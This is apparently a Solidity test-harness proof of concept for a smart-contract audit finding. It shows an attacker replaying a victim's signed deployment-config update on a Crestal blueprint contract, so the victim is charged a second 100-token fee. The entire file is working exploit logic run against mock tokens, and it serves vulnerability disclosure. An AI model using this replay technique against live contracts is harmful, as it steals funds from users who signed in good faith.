// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L11_r1 is ExhibitHarness {
    function _setup(address victim, uint256 pk)
        internal
        returns (bytes32 pid, bytes32 requestID, bytes memory sig, string memory cfg)
    {
        pid = keccak256("replay-project");
        cfg = "updatedConfig";

        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid, "proposal", workerAddress, "url", address(mockToken)
        );

        bytes32 digest = blueprint.getRequestDeploymentDigest(
            pid, cfg, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        (bytes32 pid, bytes32 requestID, bytes memory sig, string memory cfg) =
            _setup(victim, pk);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );

        uint256 beforeReplay = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, cfg, sig
        );

        uint256 afterReplay = mockToken.balanceOf(victim);
        assertEq(beforeReplay - afterReplay, 100e18, "replay did not deduct fee");
        assertEq(afterReplay, 800e18, "unexpected victim balance");
    }
}
